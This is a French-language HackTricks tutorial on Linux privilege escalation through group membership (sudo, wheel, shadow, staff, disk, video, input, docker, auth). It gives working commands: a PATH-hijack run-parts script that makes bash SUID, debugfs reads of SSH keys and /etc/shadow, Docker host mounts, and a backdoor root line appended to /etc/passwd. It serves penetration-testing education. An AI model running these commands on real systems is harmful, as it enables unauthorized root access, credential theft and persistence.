# <span class="translation-source-anchor" id="interesting-groups---linux-privesc"></span>Groupes intéressants - Élévation de privilèges Linux

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sudoadmin-groups"></span>Groupes sudo/admin

### <span class="translation-source-anchor" id="pe---method-1"></span>**Élévation de privilèges - Méthode 1**

**Parfois**, la politique **/etc/sudoers** du système (ou un fichier qu’elle inclut) contient des entrées telles que :<sup>[[3]](#references)</sup>

```bash
# Allow members of group sudo to execute any command
%sudo	ALL=(ALL:ALL) ALL

# Allow members of group admin to execute any command
%admin 	ALL=(ALL:ALL) ALL
```

Cela signifie que tout utilisateur correspondant à l’une ou l’autre entrée peut exécuter n’importe quelle commande en tant que n’importe quel utilisateur cible via `sudo` (sous réserve du reste de la politique).<sup>[[3]](#references)</sup>

Si c’est le cas, pour **devenir root, il suffit d’exécuter** :

```
sudo su
```

Si `sudo -l` autorise un appel limité à `adduser` avec un nom d’utilisateur pour seul argument, vérifiez s’il crée un groupe principal du même nom qui n’existe pas encore. Un nouveau compte appartenant à ce groupe peut obtenir des privilèges si la politique sudoers effective les accorde déjà à `%group` ; vérifiez le comportement de création du groupe ainsi que la règle du groupe avant de considérer cela comme une voie d’élévation de privilèges. La création d’un compte modifie le système ; examinez donc d’abord la politique.

### <span class="translation-source-anchor" id="pe---method-2"></span>Élévation de privilèges - Méthode 2

Recherchez tous les binaires SUID et vérifiez si le binaire **Pkexec** est présent :

```bash
find / -perm -4000 2>/dev/null
```

Si **pkexec est un binaire SUID**, il peut exécuter un programme en tant qu’un autre utilisateur uniquement si polkit autorise l’action demandée ; le bit SUID ne garantit pas à lui seul l’accès root. Vérifiez la politique installée et les autorisations de la session cible au lieu de supposer que l’appartenance à **sudo** ou **admin** suffit.<sup>[[4]](#references)[[5]](#references)</sup>

Pour la voie distincte [CVE-2021-4034](https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt), vérifiez d’abord que `pkexec` est un fichier exécutable **appartenant à root et doté du bit SUID** . Un binaire installé sans ce bit ne correspond pas à l’élévation locale de privilèges SUID décrite dans l’avis. Une chaîne de version amont n’est qu’un indice : les distributions peuvent [rétroporter le correctif dans des versions plus anciennes du paquet](https://ubuntu.com/security/CVE-2021-4034) ; vérifiez donc le paquet fournisseur installé et les mesures d’atténuation avant de le déclarer vulnérable.

[CVE-2021-3560](https://securitylab.github.com/advisories/GHSL-2021-074-polkit/) concerne une autre voie polkit : une condition de concurrence lors de l’autorisation D-Bus, et non une faille SUID de `pkexec`. Examinez le paquet polkit du fournisseur installé et vérifiez si une action D-Bus privilégiée accessible peut permettre une modification utile ; une voie de création de compte nécessite également un service adapté, tel qu’AccountsService, et l’accès sudo du nouveau groupe dépend de la politique sudo effective. Une version de polkit signalée ou la simple présence d’un service ne constitue qu’un indice, en particulier lorsque les fournisseurs [rétroportent des correctifs](https://access.redhat.com/security/cve/cve-2021-3560). L’énumération passive ne doit pas déclencher la condition de concurrence.

Sur les distributions qui utilisent encore l’ancien moteur Local Authority, examinez ses règles de groupe avec :

```bash
cat /etc/polkit-1/localauthority.conf.d/*
```

Les noms de groupe concernés et les valeurs par défaut varient selon la distribution ; un groupe n’est utile ici que si la politique locale le mentionne.<sup>[[5]](#references)</sup>

Pour **devenir root, vous pouvez exécuter** :

```bash
pkexec "/bin/sh" #Authentication is required according to the local policy
```

Si vous essayez d’exécuter **pkexec** et obtenez cette **erreur** :

```bash
polkit-agent-helper-1: error response to PolicyKit daemon: GDBus.Error:org.freedesktop.PolicyKit1.Error.Failed: No session for cookie
==== AUTHENTICATION FAILED ===
Error executing command as another user: Not authorized
```

Dans une session SSH sans agent d’authentification enregistré, `pkexec` peut échouer avec cette erreur même si la politique autoriserait autrement l’action ; la documentation de polkit présente `pkttyagent` comme un agent d’authentification textuel pour les sessions sans environnement de bureau. Le comportement exact dépend de la version et de la distribution ; vérifiez donc la politique locale et la configuration de l’agent. Une solution de contournement signalée pour les versions concernées de NixOS utilise **2 sessions SSH différentes**.<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

Une ACL qui interdit à un compte d’accéder à `su` régit cet exécutable, et non toutes les voies permettant d’effectuer une action autorisée par un administrateur. Si un identifiant d’administrateur est exposé indépendamment, vérifiez si une action distincte, telle que le démarrage d’un service système transitoire via `systemd-run`, est autorisée par la politique polkit effective, quelle identité l’agent d’authentification accepte et quelle identité utiliserait le service résultant. [Polkit distingue l’authentification en tant que propriétaire de la session de celle en tant qu’administrateur](https://polkit.pages.freedesktop.org/polkit/polkit.8.html), tandis que [systemd-run peut demander au gestionnaire système de créer un service transitoire](https://systemd.io/CONTROL_GROUP_INTERFACE/). Une entrée d’historique, une commande installée ou un fichier de politique lisible ne suffisent pas à établir une autorisation ou la validité d’un identifiant ; un examen passif ne doit ni soumettre d’identifiants ni démarrer une unité.

```bash:session1
echo $$ #Step1: Get current PID
pkexec "/bin/bash" #Step 3, execute pkexec
#Step 5, if correctly authenticate, you will have a root session
```

```bash:session2
pkttyagent --process <PID of session1> #Step 2, attach pkttyagent to session1
#Step 4, you will be asked in this session to authenticate to pkexec
```

## <span class="translation-source-anchor" id="wheel-group"></span>Groupe wheel

Il arrive qu’une politique sudoers contienne également cette entrée :

```
%wheel	ALL=(ALL:ALL) ALL
```

Cela signifie que tout utilisateur correspondant à l’entrée peut exécuter n’importe quelle commande en tant que n’importe quel utilisateur cible via `sudo` (sous réserve du reste de la politique).<sup>[[3]](#references)</sup>

Dans ce cas, pour **devenir root, il suffit d’exécuter** :

```
sudo su
```

## <span class="translation-source-anchor" id="shadow-group"></span>Groupe shadow

Sur les systèmes dont les permissions le permettent, les utilisateurs du groupe **shadow** peuvent **lire** **/etc/shadow** ; vérifiez les permissions et les ACL effectives sur la cible :<sup>[[6]](#references)[[7]](#references)</sup>

```
-rw-r----- 1 root shadow 1824 Apr 26 19:10 /etc/shadow
```

Lisez donc le fichier et essayez de **casser quelques hachages**.

Précision rapide sur l’état des comptes lors de l’analyse des hachages :
- Les entrées contenant `!` ou `*` ne permettent généralement pas une connexion interactive par mot de passe.
- `!hash` signifie que le mot de passe a été verrouillé ; les caractères restants représentent le champ du mot de passe avant son verrouillage.
- Un champ contenant `*` ne constitue pas un hachage `crypt(3)` valide et empêche la connexion par mot de passe UNIX ; n’en déduisez pas si un mot de passe avait été défini auparavant.
Cela reste utile pour classer les comptes, même si la connexion directe est bloquée.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="staff-group"></span>Groupe staff

**staff** : permet aux utilisateurs d’apporter des modifications locales au système (`/usr/local`) sans avoir besoin des privilèges root (notez que les exécutables de `/usr/local/bin` figurent dans la variable PATH de tous les utilisateurs et peuvent « remplacer » les exécutables de `/bin` et `/usr/bin` portant le même nom). À comparer au groupe « adm », davantage lié à la surveillance et à la sécurité.<sup>[[2]](#references)[[7]](#references)</sup>

Dans les configurations Debian où `/usr/local/bin` précède `/usr/bin` dans `PATH` (comme dans les exemples ci-dessous), une commande sans chemin explicite désigne d’abord la copie de `/usr/local/bin` ; vérifiez la valeur effective de `PATH` sur la cible.

```bash
$ echo $PATH
/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

# echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

Si un processus privilégié résout une commande sans chemin explicite en passant par un `/usr/local/bin` modifiable, remplacer cette commande peut permettre son exécution avec les privilèges du processus ; vérifiez le chemin effectif et le déclencheur avant tout test.

Sur les systèmes Ubuntu, `pam_motd` exécute des scripts exécutables via `run-parts --lsbsysinit` en tant que root lors de la connexion ; les tâches cron peuvent également utiliser `run-parts`, mais cela dépend de la distribution et de la configuration.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
$ cat /etc/crontab | grep run-parts
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

Lors d’une nouvelle connexion SSH, `pspy` peut aider à confirmer si ce chemin est réellement exécuté sur la cible ; il permet d’observer les lignes de commande des processus sans privilèges root.<sup>[[10]](#references)[[12]](#references)</sup>

```bash
$ pspy64
2024/02/01 22:02:08 CMD: UID=0     PID=1      | init [2]
2024/02/01 22:02:10 CMD: UID=0     PID=17883  | sshd: [accepted]
2024/02/01 22:02:10 CMD: UID=0     PID=17884  | sshd: [accepted]
2024/02/01 22:02:14 CMD: UID=0     PID=17886  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17887  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17888  | run-parts --lsbsysinit /etc/update-motd.d
2024/02/01 22:02:14 CMD: UID=0     PID=17889  | uname -rnsom
2024/02/01 22:02:14 CMD: UID=0     PID=17890  | sshd: mane [priv]
2024/02/01 22:02:15 CMD: UID=0     PID=17891  | -bash
```

**Exploitation**

```bash
# 0x1 Add a run-parts script in /usr/local/bin/
$ vi /usr/local/bin/run-parts
#! /bin/bash
chmod 4777 /bin/bash

# 0x2 Don't forget to add a execute permission
$ chmod +x /usr/local/bin/run-parts

# 0x3 start a new ssh sesstion to trigger the run-parts program

# 0x4 check premission for `u+s`
$ ls -la /bin/bash
-rwsrwxrwx 1 root root 1099016 May 15  2017 /bin/bash

# 0x5 root it
$ /bin/bash -p
```

## <span class="translation-source-anchor" id="disk-group"></span>Groupe disk

L’appartenance au groupe **disk** peut donner un accès brut aux périphériques de bloc et se trouve souvent **proche d’un accès root** ; Debian indique qu’elle équivaut en grande partie à root, mais vérifiez les autorisations réelles des périphériques et la configuration du stockage sur la cible.<sup>[[7]](#references)</sup>

Les chemins de périphériques courants incluent `/dev/sd*`, mais NVMe et d’autres configurations de stockage utilisent des noms différents.

```bash
df -h #Find where "/" is mounted
debugfs /dev/sda1
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow
```

`debugfs` fonctionne sur les systèmes de fichiers ext2/ext3/ext4 ; les chemins tels que `/root` et `/etc/shadow` ci-dessus désignent des fichiers à l’intérieur du système de fichiers ouvert, tandis que le deuxième argument de `dump` est un chemin de sortie sur le système de fichiers natif.<sup>[[8]](#references)</sup> Par exemple, cela extrait `/tmp/asd1.txt` du système de fichiers ouvert vers `/tmp/asd2.txt` sur le système de fichiers natif :

```bash
debugfs /dev/sda1
debugfs:  dump /tmp/asd1.txt /tmp/asd2.txt
```

L’option `-w` ouvre le système de fichiers en lecture-écriture, et la commande `write` copie un fichier natif dans le système de fichiers ouvert. Évitez de l’utiliser sur un système de fichiers actif monté, car des modifications directes peuvent le corrompre ; si possible, travaillez à partir d’une image hors ligne.<sup>[[8]](#references)</sup>

```bash
debugfs -w /dev/sda1
debugfs:  write /tmp/asd1.txt /tmp/asd2.txt
```

## <span class="translation-source-anchor" id="video-group"></span>Groupe video

À l’aide de la commande `w`, vous pouvez découvrir **qui est connecté au système** ; elle affichera un résultat semblable au suivant.<sup>[[20]](#references)</sup>

```bash
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
yossi    tty1                      22:16    5:13m  0.05s  0.04s -bash
moshe    pts/1    10.10.14.44      02:53   24:07   0.06s  0.06s /bin/bash
```

L’entrée **tty1** désigne la première console virtuelle Linux ; elle ne prouve pas à elle seule qu’un utilisateur se trouve physiquement devant la machine, notamment dans des conteneurs ou d’autres environnements.<sup>[[21]](#references)</sup>

Sur les systèmes qui exposent un périphérique framebuffer lisible, l’appartenance au groupe **video** peut donner accès à ce périphérique. L’interface framebuffer de Linux décrit `/dev/fb0` comme un périphérique mémoire lisible dont le contenu peut être copié pour obtenir une capture d’écran ; le chemin `/sys/class/graphics/fb0/virtual_size` n’est disponible que si cet attribut sysfs fbdev est présent, vérifiez donc d’abord la cible.<sup>[[7]](#references)[[9]](#references)</sup>

```bash
cat /dev/fb0 > /tmp/screen.raw
cat /sys/class/graphics/fb0/virtual_size
```

Si la version de **GIMP** installée propose un importateur de données brutes, ouvrez **`screen.raw`** avec celui-ci ; la prise en charge et les commandes varient selon la version et le plug-in.<sup>[[22]](#references)</sup>

![Groupe disk - Groupe video : pour ouvrir l’image brute, vous pouvez utiliser GIMP ; sélectionnez le fichier screen.raw et choisissez le type de fichier Données d’image brutes](<../../../images/image (463).png>)

Réglez la largeur et la hauteur de l’image selon la géométrie du framebuffer ; essayez les formats de pixels/types d’image disponibles jusqu’à ce que le résultat soit lisible.<sup>[[9]](#references)</sup>

![Groupe disk - Groupe video : modifiez ensuite la largeur et la hauteur pour qu’elles correspondent à celles de l’écran, puis essayez différents types d’image (et choisissez celui qui affiche le mieux l’écran)](<../../../images/image (317).png>)

## <span class="translation-source-anchor" id="input-group"></span>Groupe input

Sur les systèmes où le groupe `input` dispose d’un accès en lecture aux périphériques d’événements du clavier, un membre peut observer les frappes brutes provenant de ce périphérique. Vérifiez d’abord les permissions effectives et les ACL : un siège local actif peut plutôt obtenir l’accès via une ACL `uaccess`, et le nom du groupe à lui seul ne garantit pas l’accès.<sup>[[23]](#references)[[24]](#references)</sup>

Repérez le gestionnaire `eventX` du clavier, vérifiez que le compte actuel peut lire son nœud, puis surveillez un court test autorisé avec `evtest`. N’utilisez **pas** `--grab` : cette option prend le contrôle exclusif et peut empêcher d’autres applications de recevoir les entrées.<sup>[[25]](#references)[[26]](#references)</sup>

```bash
id -nG
cat /proc/bus/input/devices            # Match the keyboard name with its eventX handler
ls -l /dev/input/by-id/*event-kbd      # If persistent keyboard links exist
getfacl /dev/input/eventX             # Check effective group/seat ACL access
evtest /dev/input/eventX              # Stop with Ctrl-C after the test
```

`EV_KEY` signale des codes de touche plutôt que du texte final : la valeur `1` correspond à l’appui, `0` au relâchement et `2` à la répétition. Cela peut révéler les touches saisies lors d’une autre session avec ce clavier physique, y compris des identifiants, mais ne confère pas en soi un accès root. Un compositeur de bureau ne supprime pas l’accès au nœud de périphérique brut.<sup>[[25]](#references)</sup>

Pour les vérifications plus générales de l’identité et de la session, consultez [utilisateurs et sessions](../user-and-session-triage.md).

## <span class="translation-source-anchor" id="root-group"></span>Groupe root

L’appartenance au groupe **root** ne confère pas l’UID de root, mais les fichiers modifiables par le groupe et appartenant à `root` peuvent tout de même présenter un intérêt lorsque des services ou bibliothèques privilégiés les utilisent. Vérifiez les permissions réelles du fichier et son mode d’utilisation avant de le considérer comme une voie d’escalade de privilèges.

**Vérifiez quels fichiers les membres du groupe root peuvent modifier** :

```bash
find / -group root -perm -g=w 2>/dev/null
```

## <span class="translation-source-anchor" id="docker-group"></span>Groupe Docker

Sur les installations rootful standard, l’appartenance au groupe `docker` confère un accès de niveau root au démon Docker. Comme les montages bind sont en lecture-écriture par défaut, un utilisateur qui peut contrôler ce démon peut monter le `/` de l’hôte dans un conteneur et modifier les fichiers de l’hôte ; cela lui donne en pratique les droits root sur l’hôte.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

L’appartenance au groupe peut ne pas être synchronisée entre `/etc/group`, `/etc/gshadow` et le jeton du processus actuel. Si un utilisateur est absent de `id -nG`, mais que `newgrp docker` réussit, vérifiez le groupe indiqué par `id` dans le nouveau shell et testez si le socket Docker est réellement accessible en écriture et dessert un démon rootful. Le nom du groupe à lui seul ne prouve pas le contrôle de l’hôte. Limitez toute sonde automatisée `newgrp` afin qu’une demande de mot de passe ne bloque pas l’énumération.

```bash
docker image #Get images from the docker service

#Get a shell inside a docker container with access as root to the filesystem
docker run -it --rm -v /:/mnt <imagename> chroot /mnt bash
#If you want full access from the host, create a backdoor in the passwd file
echo 'toor:$1$.ZcF5ts0$i4k6rQYzeegUkacRCvfxC0:0:0:root:/root:/bin/sh' >> /etc/passwd

#Ifyou just want filesystem and network access you can startthe following container:
docker run --rm -it --pid=host --net=host --privileged -v /:/mnt <imagename> chroot /mnt bash
```

Enfin, si aucune des suggestions précédentes ne vous convient, ou si elles ne fonctionnent pas pour une raison quelconque (pare-feu de l’API Docker ?), vous pouvez toujours essayer d’**exécuter un conteneur privilégié et de vous en échapper** , comme expliqué ici :

{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

Si vous avez les permissions d’écriture sur le socket Docker, lisez [**cet article sur l’escalade de privilèges en exploitant le socket Docker**](../../linux-basics/linux-privilege-escalation/index.html#writable-docker-socket).

{{#ref}}
https://github.com/KrustyHack/docker-privilege-escalation
{{#endref}}

{{#ref}}
https://fosterelli.co/privilege-escalation-via-docker.html
{{#endref}}

## <span class="translation-source-anchor" id="lxclxd-group"></span>Groupe lxc/lxd

{{#ref}}
lxd-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="adm-group"></span>Groupe Adm

En général, les **membres** du groupe **`adm`** ont la permission de **lire les fichiers journaux** situés dans _/var/log/_.\
Par conséquent, si vous avez compromis un utilisateur de ce groupe, vous devriez absolument **consulter les journaux**.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="backup--operator--lp--mail-groups"></span>Groupes backup / operator / lp / mail

Ces groupes ont des significations qui varient selon les services et les distributions. Debian décrit `backup` comme un groupe délégué pour la sauvegarde et la restauration, `lp` comme un groupe pour les démons d’impression et `mail` comme un groupe pour `/var/mail` ; vérifiez donc les permissions locales avant de considérer l’appartenance à ces groupes comme une voie d’escalade de privilèges.<sup>[[7]](#references)</sup>

Il s’agit souvent de vecteurs de **découverte d’identifiants** plutôt que de vecteurs d’accès direct à root :
- **backup** : peut donner accès à des archives contenant des configurations, des clés, des vidages de bases de données ou des jetons.
- **operator** : accès opérationnel propre à la plateforme, susceptible de révéler des données d’exécution sensibles.
- **lp** : les files d’attente et répertoires de spoule d’impression peuvent contenir le contenu de documents.
- **mail** : les fichiers de spoule de courrier peuvent révéler des liens de réinitialisation, des codes OTP et des identifiants internes.

Considérez l’appartenance à ce groupe comme une exposition de données à haut risque et recherchez la réutilisation de mots de passe ou de jetons.

## <span class="translation-source-anchor" id="auth-group"></span>Groupe auth

Sur OpenBSD, lorsque S/Key est configuré, `/etc/skey` appartient à `root:auth` et l’accès à ses enregistrements nécessite le groupe `auth` ; Les enregistrements YubiKey sont stockés dans `/var/db/yubikey`.<sup>[[16]](#references)[[17]](#references)</sup> Une configuration vulnérable d’OpenBSD 6.6 avec S/Key ou YubiKey activé permettait à des utilisateurs locaux disposant des privilèges `auth` de devenir root ; Qualys documente les prérequis et la chaîne d’exploitation, et le PoC associé les met en œuvre.<sup>[[18]](#references)[[19]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Authentification pkexec/pkttyagent sans session graphique (problème NixOS n° 18012)](https://github.com/NixOS/nixpkgs/issues/18012#issuecomment-335350903)
- [2] [Groupes système — wiki Debian](https://wiki.debian.org/SystemGroups)
- [3] [sudoers(5) — sudo — pages de manuel Debian](https://manpages.debian.org/bookworm/sudo/sudoers.5.en.html)
- [4] [pkexec — manuel de référence de polkit](https://polkit.pages.freedesktop.org/polkit/pkexec.1.html)
- [5] [polkit — manuel de référence de polkit](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)
- [6] [shadow(5) — page de manuel Linux](https://man7.org/linux/man-pages/man5/shadow.5.html)
- [7] [Manuel de sécurisation de Debian](https://www.debian.org/doc/manuals/securing-debian-manual/securing-debian-manual.en.pdf)
- [8] [debugfs(8) — page de manuel Linux](https://www.man7.org/linux/man-pages/man8/debugfs.8.html)
- [9] [Le périphérique framebuffer — documentation du noyau Linux](https://docs.kernel.org/fb/framebuffer.html)
- [10] [update-motd(5) — pages de manuel Ubuntu](https://manpages.ubuntu.com/manpages/resolute/man5/update-motd.5.html)
- [11] [run-parts(8) — pages de manuel Debian](https://manpages.debian.org/unstable/debianutils/run-parts.8.en.html)
- [12] [pspy — surveillance des processus Linux sans privilèges](https://github.com/DominicBreuker/pspy)
- [13] [Docker Engine security](https://docs.docker.com/engine/security/)
- [14] [Gérer Docker en tant qu’utilisateur non root](https://docs.docker.com/engine/install/linux-postinstall)
- [15] [Exécuter des conteneurs — documentation Docker](https://docs.docker.com/engine/containers/run/)
- [16] [skey(5) — pages de manuel OpenBSD](https://man.openbsd.org/skey.5)
- [17] [login_yubikey(8) — pages de manuel OpenBSD](https://man.openbsd.org/login_yubikey.8)
- [18] [Vulnérabilités d’authentification dans OpenBSD — avis de sécurité Qualys](https://www.openwall.com/lists/oss-security/2019/12/04/5)
- [19] [openbsd-authroot — PoC d’exploitation locale](https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-19520/openbsd-authroot)
- [20] [w(1) — page de manuel Linux](https://man7.org/linux/man-pages/man1/w.1.html)
- [21] [Périphériques alloués par Linux (version 4.x et ultérieure)](https://docs.kernel.org/6.16/admin-guide/devices.html)
- [22] [Importation et exportation d’images — Documentation de GIMP](https://docs.gimp.org/3.0/en/gimp-prefs-import-export.html)
- [23] [Conseils sur les permissions du périphérique beep — Sources Debian](https://sources.debian.org/src/beep/1.4.9-1/PERMISSIONS.md)
- [24] [sd-login — manuel de systemd](https://freedesktop.org/software/systemd/man/latest/sd-login.html)
- [25] [Codes d’événements d’entrée — Documentation du noyau Linux](https://docs.kernel.org/5.18/input/event-codes.html)
- [26] [evtest(1) — pages de manuel Debian](https://manpages.debian.org/bookworm/evtest/evtest.1.en.html)
{{#include ../../../banners/hacktricks-training.md}}
